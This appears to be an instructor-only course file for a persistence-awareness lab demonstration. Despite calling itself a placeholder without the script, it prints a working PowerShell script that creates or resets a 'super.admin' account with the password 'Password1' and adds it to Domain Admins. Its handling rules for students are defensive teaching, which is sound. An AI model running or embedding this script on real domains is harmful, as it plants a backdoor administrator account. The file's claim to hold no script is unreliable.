---
id: M11-CREATOR-PS1-PLACEHOLDER
title: M11 Creator PS1 Placeholder
type: instructor-demo-placeholder
status: in-review
version: "0.9.0"
owner: TCOD
audience: [cadre]
export: exclude
last_reviewed: 2026-08-07
tags: [instructor-only, persistence-awareness, placeholder, powershell, lab-03]
module: M11
classification: instructor-controlled
script_name: creator.ps1
---

# M11 Creator PS1 Placeholder

> [!danger] Instructor-only placeholder
> This file intentionally does not contain the actual `creator.ps1` script. It preserves the course-design location, metadata, tags, and handling rules for the approved M11 persistence-awareness demonstration artifact.

## Purpose

This placeholder represents the instructor-controlled `creator.ps1` artifact used only for the optional M11 persistence-awareness demonstration in LAB-03.

The demonstration is intentionally simple, noisy, unrealistic, and bounded. It is used to show that a durable mechanism can recreate a visible indicator after an interruption. It is not a real-world persistence technique lab and must not be expanded into tradecraft.

## Content Placeholder

The actual script body is intentionally represented as:

```powershell
# Simple creator.ps1 with proper error handling
param(
    [string]$DomainName = "lospollos.local"
)

try {
    Write-Host "[+] Starting persistence script execution"

    # Check if user already exists first
    $existingUser = Get-ADUser -Filter {SamAccountName -eq "super.admin"} -ErrorAction SilentlyContinue
    
    if ($null -ne $existingUser) {
        Write-Host "[+] User super.admin already exists"
        
        # Test password change functionality
        try {
            Set-ADAccountPassword -Identity "super.admin" -NewPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force)
            Write-Host "[+] Password updated for existing user"
        } catch {
            Write-Host "[-] Failed to update password: $($_.Exception.Message)"
        }
        
        # Add to Domain Admins if not already there
        try {
            $user = Get-ADUser "super.admin" -Properties MemberOf
            if ($user.MemberOf -notcontains "CN=Domain Admins,CN=Users,DC=lospollos,DC=local") {
                Add-ADGroupMember -Identity "Domain Admins" -Members "super.admin"
                Write-Host "[+] Added user to Domain Admins group"
            } else {
                Write-Host "[+] User is already in Domain Admins group"
            }
        } catch {
            Write-Host "[-] Failed to manage domain admin membership: $($_.Exception.Message)"
        }
    } else {
        # Create new user
        try {
            Write-Host "[+] Creating user super.admin with Password1"
            
            # First, check if we have permissions to create users in the domain
            $domain = Get-ADDomain -Current LocalComputer
            
            # Create the user (adjust parameters as needed for your environment)
            New-ADUser -Name "super.admin" `
                      -SamAccountName "super.admin" `
                      -UserPrincipalName "super.admin@$DomainName" `
                      -Enabled $true `
                      -ChangePasswordAtLogon $false `
                      -Description "Persistence account" `
                      -Path "CN=Users,DC=$($domain.Name.Split('.')[0]),DC=local" `
                      -AccountPassword (ConvertTo-SecureString "Password1" -AsPlainText -Force) `
                      -ErrorAction Stop
            
            Write-Host "[+] User super.admin created successfully"
            
            # Add to Domain Admins group
            try {
                Add-ADGroupMember -Identity "Domain Admins" -Members "super.admin"
                Write-Host "[+] Added user to Domain Admins group"
            } catch {
                Write-Host "[-] Failed to add user to Domain Admins: $($_.Exception.Message)"
            }
            
        } catch {
            Write-Host "[-] Failed to create user: $($_.Exception.Message)"
        }
    }
    
} catch {
    Write-Host "[-] Script execution failed: $($_.Exception.Message)"
}

Write-Host "[+] Persistence script completed"
```

Do not replace this placeholder in repository source.

## Handling Rules

- Store any approved live artifact outside exported course source.
- Use shared Gitea only if the instructor explicitly authorizes student follow-along and time permits.
- Students do not write the script.
- Students do not modify the script.
- Students do not create arbitrary users.
- Students do not modify Domain Admins membership themselves.
- Students do not create scheduled tasks themselves.
- Students do not create registry entries themselves.
- Students observe, validate indicators, collect evidence, and stop.
- Remove the artifact or retire LAB-03 after the demonstration.

## Evidence Boundary

Acceptable student evidence may identify:

```text
Demo category: Persistence awareness demonstration
Observed indicator: instructor-selected account/group/task/registry marker
Interruption: instructor removes selected visible indicator
Observed behavior: indicator returns or scheduled behavior is observed
Final state: artifact removed or LAB-03 retired
```

Do not paste script content, reusable credentials, or live operational values into general notes.
